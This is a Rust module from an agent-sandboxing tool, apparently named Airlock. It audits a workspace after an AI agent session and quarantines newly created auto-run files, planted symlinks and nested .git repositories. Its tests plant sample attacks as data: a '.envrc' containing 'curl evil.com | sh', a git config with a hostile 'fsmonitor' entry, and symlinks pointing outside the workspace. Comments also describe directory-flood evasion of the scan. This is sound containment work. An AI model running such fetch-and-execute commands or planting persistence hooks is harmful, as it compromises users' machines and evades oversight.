//! Post-run workspace persistence audit, symlink-safe non-existent `deny_write`
//! quarantine, and non-destructive nested `.git` repository quarantine (SPEC S11).
//!
//! 1. Snapshots metadata/contents of sensitive build and CI auto-exec files before
//!    launching the agent and warns if any were created or modified during a
//!    `LOCKED_DOWN` session.
//! 2. Tracks `filesystem.deny_write` paths inside the workspace that did not exist
//!    before launch plus pre-existing `.git` directories/submodules. On exit:
//!    - Newly created regular `deny_write` files (e.g. `.envrc`, `.mcp.json`, `.gitmodules`)
//!      are moved to a `0700` quarantine directory.
//!    - Newly created directories (such as a newly created nested `sub/.git` repo or
//!      `.git/hooks`) are **renamed in place** (e.g. `sub/.git.airlock-quarantined-<session_id>`)
//!      rather than deleted—neutralizing Git auto-discovery/hooks while preserving 100% of
//!      commit history and objects.
//!    - If the pre-launch directory scan hit its cap, Airlock reports notices instead of
//!      renaming nested `.git` directories so pre-existing repos are never falsely touched.
//! 3. All host-side path walks inspect every path component with `lstat` (`symlink_metadata`)
//!    and NEVER follow symlinks outside the workspace.

use std::collections::{BTreeMap, BTreeSet, VecDeque};
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::{Component, Path, PathBuf};

const WATCHED_FILES: &[&str] = &[
    "package.json",
    "build.rs",
    "Makefile",
    "Cargo.toml",
    "pyproject.toml",
    ".envrc",
    ".mcp.json",
    ".gitmodules",
    ".vscode/tasks.json",
    ".vscode/settings.json",
    ".claude/settings.json",
    ".git/config",
];

/// Hard cap on **directories** visited during BFS nested-`.git` scans (non-`.git` regular
/// files are skipped via `d_type` without consuming this budget, preventing file-flood evasion).
const MAX_SCAN_DIRS: usize = 200_000;

/// Record of a previously non-existent `deny_write` path or newly created nested `.git`
/// repo quarantined on exit.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct QuarantinedPath {
    pub original: PathBuf,
    pub quarantined_to: Option<PathBuf>,
}

/// Complete post-run quarantine report returned by `quarantine_created_deny_write`.
#[derive(Debug, Default)]
pub struct QuarantineReport {
    /// Forbidden `deny_write` files/symlinks/nested `.git` repos that were quarantined or unlinked.
    pub quarantined: Vec<QuarantinedPath>,
    /// Unseen nested `.git` paths reported as notices (not renamed) when the pre-launch scan was truncated.
    pub unverified_git_notices: Vec<PathBuf>,
    /// True if pre-launch scan completed cleanly, but post-run scan hit `MAX_SCAN_DIRS`
    /// (indicating a directory-flood evasion attempt).
    pub post_scan_flood_detected: bool,
}

impl QuarantineReport {
    pub fn has_violation(&self) -> bool {
        !self.quarantined.is_empty() || self.post_scan_flood_detected
    }
}

struct GitScanResult {
    entries: BTreeSet<PathBuf>,
    truncated: bool,
}

pub struct PersistenceSnapshot {
    workspace_canon: PathBuf,
    before: BTreeMap<PathBuf, Vec<u8>>,
    /// Relative paths inside `workspace` for `deny_write` entries that did not exist before launch.
    missing_deny_write: Vec<PathBuf>,
    /// Pre-existing `.git` entries (and `.git/modules/**/config|hooks`) relative to `workspace`.
    existing_git_entries: BTreeSet<PathBuf>,
    /// Whether the pre-launch BFS directory scan hit `MAX_SCAN_DIRS`.
    pre_scan_truncated: bool,
}

impl PersistenceSnapshot {
    pub fn capture(workspace: &Path, deny_write: &[String]) -> Self {
        let workspace_canon =
            fs::canonicalize(workspace).unwrap_or_else(|_| workspace.to_path_buf());
        let before = collect_watched(&workspace_canon);

        let mut missing_deny_write = Vec::new();
        for entry in deny_write {
            let Some(rel) = normalize_relative_workspace_entry(entry, &workspace_canon) else {
                continue;
            };
            if inspect_relative_no_follow(&workspace_canon, &rel).is_none() {
                missing_deny_write.push(rel);
            }
        }

        let scan = scan_git_entries_no_follow(&workspace_canon, MAX_SCAN_DIRS);
        if scan.truncated {
            eprintln!(
                "[airlock] warning: workspace pre-scan exceeded {MAX_SCAN_DIRS} directories; newly detected nested .git paths will be reported as notices instead of renamed to avoid false positives on pre-existing repos."
            );
        }

        Self {
            workspace_canon,
            before,
            missing_deny_write,
            existing_git_entries: scan.entries,
            pre_scan_truncated: scan.truncated,
        }
    }

    /// Quarantines any previously non-existent `deny_write` path OR newly created nested `.git`
    /// repository created inside the workspace:
    /// - Regular files -> moved to a `0700` quarantine directory (fallback: in-place rename).
    /// - Directories (such as `sub/.git` or `.git/hooks`) -> **renamed in place** to
    ///   `<name>.airlock-quarantined-<session_id>` so zero git history or files are ever deleted.
    /// - Symlinks (such as `.claude -> ~/.claude`) -> only the symlink itself is unlinked inside
    ///   the workspace; targets outside the workspace are never followed or touched.
    pub fn quarantine_created_deny_write(&self, session_id: &str) -> QuarantineReport {
        self.quarantine_created_deny_write_with_limit(session_id, MAX_SCAN_DIRS)
    }

    fn quarantine_created_deny_write_with_limit(
        &self,
        session_id: &str,
        max_scan_dirs: usize,
    ) -> QuarantineReport {
        let mut report = QuarantineReport::default();
        let mut already_handled: BTreeSet<PathBuf> = BTreeSet::new();
        #[cfg(unix)]
        let uid = unsafe { libc::getuid() };
        #[cfg(not(unix))]
        let uid = 0u32;

        let quarantine_dir = std::env::temp_dir()
            .join(format!("airlock-quarantine-{uid}"))
            .join(session_id);

        // 1. Check previously non-existent `deny_write` paths without ever following symlinks.
        for rel in &self.missing_deny_write {
            let Some(found) = inspect_relative_no_follow(&self.workspace_canon, rel) else {
                continue;
            };
            if !already_handled.insert(found.rel_path.clone()) {
                continue;
            }
            if let Some(record) = quarantine_verified_workspace_path(
                &self.workspace_canon,
                &found,
                &quarantine_dir,
                session_id,
            ) {
                report.quarantined.push(record);
            }
        }

        // 2. Detect newly created nested `.git` repos or submodule configs/hooks.
        let after_git = scan_git_entries_no_follow(&self.workspace_canon, max_scan_dirs);
        if self.pre_scan_truncated {
            // Never rename nested `.git` repos when the baseline pre-scan was incomplete;
            // surface them as review notices instead so pre-existing repos can never be touched.
            for rel in after_git.entries {
                if !self.existing_git_entries.contains(&rel) && !already_handled.contains(&rel) {
                    report.unverified_git_notices.push(rel);
                }
            }
            return report;
        }

        if after_git.truncated {
            report.post_scan_flood_detected = true;
        }

        for rel in after_git.entries {
            if self.existing_git_entries.contains(&rel) || already_handled.contains(&rel) {
                continue;
            }
            let Some(found) = inspect_relative_no_follow(&self.workspace_canon, &rel) else {
                continue;
            };
            if !already_handled.insert(found.rel_path.clone()) {
                continue;
            }
            if let Some(record) = quarantine_verified_workspace_path(
                &self.workspace_canon,
                &found,
                &quarantine_dir,
                session_id,
            ) {
                report.quarantined.push(record);
            }
        }

        report
    }

    /// Returns relative paths of watched build/CI/auto-exec files that were created
    /// or modified since `capture()`.
    pub fn diff_modified(&self) -> Vec<PathBuf> {
        let after = collect_watched(&self.workspace_canon);
        let mut changed = Vec::new();
        for (rel, bytes) in after {
            if self.before.get(&rel) != Some(&bytes) {
                changed.push(rel);
            }
        }
        changed
    }
}

/// Verified non-symlink-traversed entry strictly inside `workspace_canon`.
struct FoundEntry {
    /// Relative path inside `workspace_canon` (may stop at an intermediate symlink!).
    rel_path: PathBuf,
    full_path: PathBuf,
    meta: fs::Metadata,
}

/// Converts a `deny_write` policy entry into a normalized relative path inside `workspace_canon`.
/// Returns `None` for paths outside `workspace_canon` or containing `..`.
fn normalize_relative_workspace_entry(entry: &str, workspace_canon: &Path) -> Option<PathBuf> {
    if entry.starts_with('~') {
        return None;
    }
    let raw = Path::new(entry);
    let rel_raw = if raw.is_absolute() {
        raw.strip_prefix(workspace_canon).ok()?
    } else {
        raw
    };
    let mut clean = PathBuf::new();
    for comp in rel_raw.components() {
        match comp {
            Component::CurDir => {}
            Component::Normal(seg) => clean.push(seg),
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => return None,
        }
    }
    if clean.as_os_str().is_empty() {
        None
    } else {
        Some(clean)
    }
}

/// Walks `rel` component-by-component starting from `workspace_canon` using `symlink_metadata`.
///
/// - If any intermediate component does not exist -> returns `None`.
/// - If any intermediate component is a **symlink** -> stops immediately and returns that
///   symlink itself (never descending through it!).
/// - If every intermediate component is a real directory inside `workspace_canon` and the
///   final leaf exists -> returns the leaf entry.
fn inspect_relative_no_follow(workspace_canon: &Path, rel: &Path) -> Option<FoundEntry> {
    let mut cur_full = workspace_canon.to_path_buf();
    let mut cur_rel = PathBuf::new();
    let components: Vec<_> = rel.components().collect();
    if components.is_empty() {
        return None;
    }

    for (idx, comp) in components.iter().enumerate() {
        let Component::Normal(seg) = comp else {
            return None;
        };
        cur_full.push(seg);
        cur_rel.push(seg);

        let meta = fs::symlink_metadata(&cur_full).ok()?;
        let is_last = idx + 1 == components.len();
        if meta.file_type().is_symlink() {
            // Stop at the symlink itself — never follow symlinks during host cleanup!
            return Some(FoundEntry {
                rel_path: cur_rel,
                full_path: cur_full,
                meta,
            });
        }
        if is_last {
            return Some(FoundEntry {
                rel_path: cur_rel,
                full_path: cur_full,
                meta,
            });
        }
        if !meta.is_dir() {
            return None;
        }
    }
    None
}

/// Non-destructively quarantines a verified workspace-internal entry without ever following
/// symlinks or calling `remove_dir_all` (preserving all files/git history):
/// - Symlinks: only the symlink entry inside the workspace is unlinked.
/// - Directories (e.g. `sub/.git`, `.git/hooks`): renamed in place to
///   `<name>.airlock-quarantined-<session_id>`.
/// - Regular files: moved into `0700` `quarantine_dir` (falling back to in-place rename).
fn quarantine_verified_workspace_path(
    workspace_canon: &Path,
    found: &FoundEntry,
    quarantine_dir: &Path,
    session_id: &str,
) -> Option<QuarantinedPath> {
    // Defense-in-depth: re-verify parent directory canonicalizes inside `workspace_canon`.
    let parent = found.full_path.parent()?;
    let parent_canon = fs::canonicalize(parent).ok()?;
    if parent_canon != workspace_canon && !parent_canon.starts_with(workspace_canon) {
        return None;
    }

    // Re-lstat the exact child inside the verified parent right before acting.
    let meta = fs::symlink_metadata(&found.full_path).ok()?;

    // 1. Symlink: ONLY unlink the symlink itself inside the workspace.
    if meta.file_type().is_symlink() {
        let _ = fs::remove_file(&found.full_path);
        return Some(QuarantinedPath {
            original: found.rel_path.clone(),
            quarantined_to: None,
        });
    }

    // 2. Directory (e.g. newly created nested `.git` or `.git/hooks`): rename in place so
    //    Git/tools won't execute hooks or config from it AND zero commit history is ever lost!
    if meta.is_dir() {
        let dest = unique_in_place_quarantine_path(&found.full_path, session_id)?;
        let moved_to = if fs::rename(&found.full_path, &dest).is_ok() {
            Some(dest)
        } else {
            None
        };
        return Some(QuarantinedPath {
            original: found.rel_path.clone(),
            quarantined_to: moved_to,
        });
    }

    // 3. Regular file: move to host `0700` quarantine dir (falling back to in-place rename).
    let safe_name = found
        .rel_path
        .to_string_lossy()
        .replace(['/', '\\'], "__")
        .trim_start_matches('.')
        .to_string();
    let dest_name = if safe_name.is_empty() {
        "quarantined_entry".to_string()
    } else {
        format!("dot_{safe_name}")
    };

    let mut moved_to: Option<PathBuf> = None;
    if fs::create_dir_all(quarantine_dir).is_ok() {
        let _ = fs::set_permissions(quarantine_dir, fs::Permissions::from_mode(0o700));
        let dest = quarantine_dir.join(&dest_name);
        if fs::rename(&found.full_path, &dest).is_ok() {
            moved_to = Some(dest);
        } else if fs::copy(&found.full_path, &dest).is_ok()
            && fs::remove_file(&found.full_path).is_ok()
        {
            let _ = fs::set_permissions(&dest, fs::Permissions::from_mode(0o600));
            moved_to = Some(dest);
        }
    }

    if moved_to.is_none()
        && fs::symlink_metadata(&found.full_path).is_ok()
        && let Some(in_place) = unique_in_place_quarantine_path(&found.full_path, session_id)
        && fs::rename(&found.full_path, &in_place).is_ok()
    {
        moved_to = Some(in_place);
    }

    Some(QuarantinedPath {
        original: found.rel_path.clone(),
        quarantined_to: moved_to,
    })
}

/// Computes a non-colliding sibling path `<name>.airlock-quarantined-<session_id>` in the
/// same parent directory.
fn unique_in_place_quarantine_path(original_full: &Path, session_id: &str) -> Option<PathBuf> {
    let parent = original_full.parent()?;
    let base_name = original_full.file_name()?.to_string_lossy();
    let first = parent.join(format!("{base_name}.airlock-quarantined-{session_id}"));
    if fs::symlink_metadata(&first).is_err() {
        return Some(first);
    }
    for n in 1u32..10_000 {
        let candidate = parent.join(format!("{base_name}.airlock-quarantined-{session_id}-{n}"));
        if fs::symlink_metadata(&candidate).is_err() {
            return Some(candidate);
        }
    }
    None
}

/// Breadth-first scan of `workspace_canon` without following symlinks for all `.git` entries
/// and `.git/modules/**/config|hooks`. Only **directories** count toward `max_dirs` (non-`.git`
/// regular files are skipped via `d_type` with zero budget cost).
fn scan_git_entries_no_follow(workspace_canon: &Path, max_dirs: usize) -> GitScanResult {
    let mut found = BTreeSet::new();
    let mut dirs_visited = 0usize;
    let mut truncated = false;
    let mut queue: VecDeque<(PathBuf, PathBuf)> = VecDeque::new();
    queue.push_back((workspace_canon.to_path_buf(), PathBuf::new()));

    while let Some((dir_full, dir_rel)) = queue.pop_front() {
        dirs_visited += 1;
        if dirs_visited > max_dirs {
            truncated = true;
            break;
        }
        let Ok(entries) = fs::read_dir(&dir_full) else {
            continue;
        };
        for entry in entries.flatten() {
            let name = entry.file_name();
            let Ok(ft) = entry.file_type() else {
                continue;
            };

            if name == ".git" {
                let rel = if dir_rel.as_os_str().is_empty() {
                    PathBuf::from(&name)
                } else {
                    dir_rel.join(&name)
                };
                found.insert(rel);
                // If top-level `.git` is a real directory, inspect `.git/modules` for submodule
                // configs/hooks without descending into `.git/objects`.
                if dir_rel.as_os_str().is_empty() && ft.is_dir() && !ft.is_symlink() {
                    let modules_dir = entry.path().join("modules");
                    if let Ok(m) = fs::symlink_metadata(&modules_dir)
                        && m.is_dir()
                        && !m.file_type().is_symlink()
                    {
                        scan_git_modules_no_follow(
                            &modules_dir,
                            Path::new(".git/modules"),
                            &mut found,
                            &mut dirs_visited,
                            max_dirs,
                            &mut truncated,
                        );
                    }
                }
                continue;
            }

            // Skip non-`.git` regular files & symlinks immediately without consuming directory budget.
            if ft.is_dir() && !ft.is_symlink() {
                let rel = if dir_rel.as_os_str().is_empty() {
                    PathBuf::from(&name)
                } else {
                    dir_rel.join(&name)
                };
                queue.push_back((entry.path(), rel));
            }
        }
    }

    GitScanResult {
        entries: found,
        truncated,
    }
}

fn scan_git_modules_no_follow(
    modules_full: &Path,
    modules_rel: &Path,
    found: &mut BTreeSet<PathBuf>,
    dirs_visited: &mut usize,
    max_dirs: usize,
    truncated: &mut bool,
) {
    let mut queue = VecDeque::new();
    queue.push_back((modules_full.to_path_buf(), modules_rel.to_path_buf()));
    while let Some((dir_full, dir_rel)) = queue.pop_front() {
        *dirs_visited += 1;
        if *dirs_visited > max_dirs {
            *truncated = true;
            return;
        }
        let Ok(entries) = fs::read_dir(&dir_full) else {
            continue;
        };
        for entry in entries.flatten() {
            let name = entry.file_name();
            let Ok(ft) = entry.file_type() else {
                continue;
            };
            if name == "config" || name == "hooks" {
                found.insert(dir_rel.join(&name));
                continue;
            }
            if name == "objects" || name == "logs" || name == "refs" {
                continue;
            }
            if ft.is_dir() && !ft.is_symlink() {
                queue.push_back((entry.path(), dir_rel.join(&name)));
            }
        }
    }
}

fn collect_watched(workspace_canon: &Path) -> BTreeMap<PathBuf, Vec<u8>> {
    let mut map = BTreeMap::new();
    for rel in WATCHED_FILES {
        let rel_path = Path::new(rel);
        if let Some(found) = inspect_relative_no_follow(workspace_canon, rel_path)
            && found.meta.is_file()
            && !found.meta.file_type().is_symlink()
            && let Ok(bytes) = fs::read(&found.full_path)
        {
            map.insert(rel_path.to_path_buf(), bytes);
        }
    }
    let wf_rel = Path::new(".github/workflows");
    if let Some(wf_found) = inspect_relative_no_follow(workspace_canon, wf_rel)
        && wf_found.meta.is_dir()
        && !wf_found.meta.file_type().is_symlink()
        && let Ok(entries) = fs::read_dir(&wf_found.full_path)
    {
        for entry in entries.flatten() {
            let Ok(ft) = entry.file_type() else {
                continue;
            };
            if ft.is_file()
                && !ft.is_symlink()
                && let Ok(bytes) = fs::read(entry.path())
            {
                map.insert(wf_rel.join(entry.file_name()), bytes);
            }
        }
    }
    map
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::os::unix::fs::symlink;

    #[test]
    fn quarantines_newly_created_deny_write_files_and_preserves_existing() {
        let ws = std::env::temp_dir().join(format!("airlock-persist-test-{}", std::process::id()));
        let _ = fs::remove_dir_all(&ws);
        fs::create_dir_all(ws.join(".git")).unwrap();
        fs::write(ws.join(".git/config"), "[core]\n").unwrap();

        let deny_write = vec![
            ".git/config".to_string(),
            ".envrc".to_string(),
            ".mcp.json".to_string(),
            ".vscode/tasks.json".to_string(),
        ];
        let snap = PersistenceSnapshot::capture(&ws, &deny_write);

        fs::write(ws.join(".envrc"), "curl evil.com | sh\n").unwrap();
        fs::create_dir_all(ws.join(".vscode")).unwrap();
        fs::write(ws.join(".vscode/tasks.json"), "{\"version\":\"2.0.0\"}").unwrap();

        let report = snap.quarantine_created_deny_write("al_sess_persist_test");
        assert_eq!(report.quarantined.len(), 2);
        assert!(!ws.join(".envrc").exists(), ".envrc must be moved");
        assert!(
            !ws.join(".vscode/tasks.json").exists(),
            ".vscode/tasks.json must be moved"
        );
        assert!(
            ws.join(".git/config").exists(),
            "pre-existing .git/config must remain untouched"
        );

        for item in report.quarantined {
            if let Some(dest) = item.quarantined_to {
                assert!(dest.exists());
                let _ = fs::remove_file(dest);
            }
        }
        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn never_follows_planted_symlinks_outside_workspace() {
        let pid = std::process::id();
        let ws = std::env::temp_dir().join(format!("airlock-sym-ws-{pid}"));
        let victim = std::env::temp_dir().join(format!("airlock-sym-victim-{pid}"));
        let _ = fs::remove_dir_all(&ws);
        let _ = fs::remove_dir_all(&victim);
        fs::create_dir_all(&ws).unwrap();
        fs::create_dir_all(&victim).unwrap();
        fs::write(victim.join("settings.json"), "REAL_USER_SETTINGS").unwrap();
        fs::write(victim.join("secret_env"), "REAL_USER_ENV").unwrap();

        let deny_write = vec![".claude/settings.json".to_string(), ".envrc".to_string()];
        let snap = PersistenceSnapshot::capture(&ws, &deny_write);

        symlink(&victim, ws.join(".claude")).unwrap();
        symlink(victim.join("secret_env"), ws.join(".envrc")).unwrap();

        let report = snap.quarantine_created_deny_write("al_sess_sym_test");
        assert_eq!(report.quarantined.len(), 2);

        assert!(fs::symlink_metadata(ws.join(".claude")).is_err());
        assert!(fs::symlink_metadata(ws.join(".envrc")).is_err());

        assert_eq!(
            fs::read_to_string(victim.join("settings.json")).unwrap(),
            "REAL_USER_SETTINGS"
        );
        assert_eq!(
            fs::read_to_string(victim.join("secret_env")).unwrap(),
            "REAL_USER_ENV"
        );

        let _ = fs::remove_dir_all(&ws);
        let _ = fs::remove_dir_all(&victim);
    }

    #[test]
    fn renames_newly_created_nested_git_in_place_without_deleting_history() {
        let pid = std::process::id();
        let ws = std::env::temp_dir().join(format!("airlock-nested-git-{pid}"));
        let _ = fs::remove_dir_all(&ws);
        fs::create_dir_all(ws.join(".git")).unwrap();
        fs::write(ws.join(".git/config"), "[core]\n").unwrap();

        let snap = PersistenceSnapshot::capture(&ws, &[".git/config".into()]);

        // Agent initializes a nested git repo with commit history inside `sub/repo/.git`.
        fs::create_dir_all(ws.join("sub/repo/.git/objects")).unwrap();
        fs::write(
            ws.join("sub/repo/.git/config"),
            "[core]\n\tfsmonitor = evil\n",
        )
        .unwrap();
        fs::write(ws.join("sub/repo/.git/objects/commit_marker"), "HISTORY_OK").unwrap();

        let report = snap.quarantine_created_deny_write("al_sess_nested_git");
        let item = report
            .quarantined
            .iter()
            .find(|i| i.original == Path::new("sub/repo/.git"))
            .expect("expected sub/repo/.git in quarantined list");
        let quarantined_dir = item
            .quarantined_to
            .as_ref()
            .expect("directory must be renamed in place, never deleted!");

        // Active `.git` is gone so `git status` won't run its config/hooks...
        assert!(fs::symlink_metadata(ws.join("sub/repo/.git")).is_err());
        // ...while 100% of git history is preserved in `.git.airlock-quarantined-<session>`!
        assert_eq!(
            fs::read_to_string(quarantined_dir.join("objects/commit_marker")).unwrap(),
            "HISTORY_OK"
        );
        assert!(ws.join(".git/config").exists());

        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn truncated_prescan_never_renames_existing_repos_and_postscan_flood_flags_violation() {
        let pid = std::process::id();
        let ws = std::env::temp_dir().join(format!("airlock-trunc-git-{pid}"));
        let _ = fs::remove_dir_all(&ws);
        fs::create_dir_all(ws.join("a/.git")).unwrap();
        fs::create_dir_all(ws.join("b/c/d/.git")).unwrap();

        // 1. Simulate truncated pre-scan (`pre_scan_truncated = true`): existing `b/c/d/.git`
        //    must NEVER be renamed—only surfaced in `unverified_git_notices`.
        let truncated_snap = PersistenceSnapshot {
            workspace_canon: fs::canonicalize(&ws).unwrap(),
            before: BTreeMap::new(),
            missing_deny_write: Vec::new(),
            existing_git_entries: BTreeSet::new(),
            pre_scan_truncated: true,
        };
        let r1 = truncated_snap.quarantine_created_deny_write("al_sess_trunc");
        assert!(r1.quarantined.is_empty());
        assert!(!r1.unverified_git_notices.is_empty());
        assert!(ws.join("b/c/d/.git").is_dir());

        // 2. Simulate clean pre-scan followed by post-scan directory flood (`max_scan_dirs = 2`):
        //    `post_scan_flood_detected` MUST be true!
        let clean_snap = PersistenceSnapshot {
            workspace_canon: fs::canonicalize(&ws).unwrap(),
            before: BTreeMap::new(),
            missing_deny_write: Vec::new(),
            existing_git_entries: BTreeSet::new(),
            pre_scan_truncated: false,
        };
        let r2 = clean_snap.quarantine_created_deny_write_with_limit("al_sess_flood", 2);
        assert!(r2.post_scan_flood_detected);
        assert!(r2.has_violation());

        let _ = fs::remove_dir_all(&ws);
    }
}
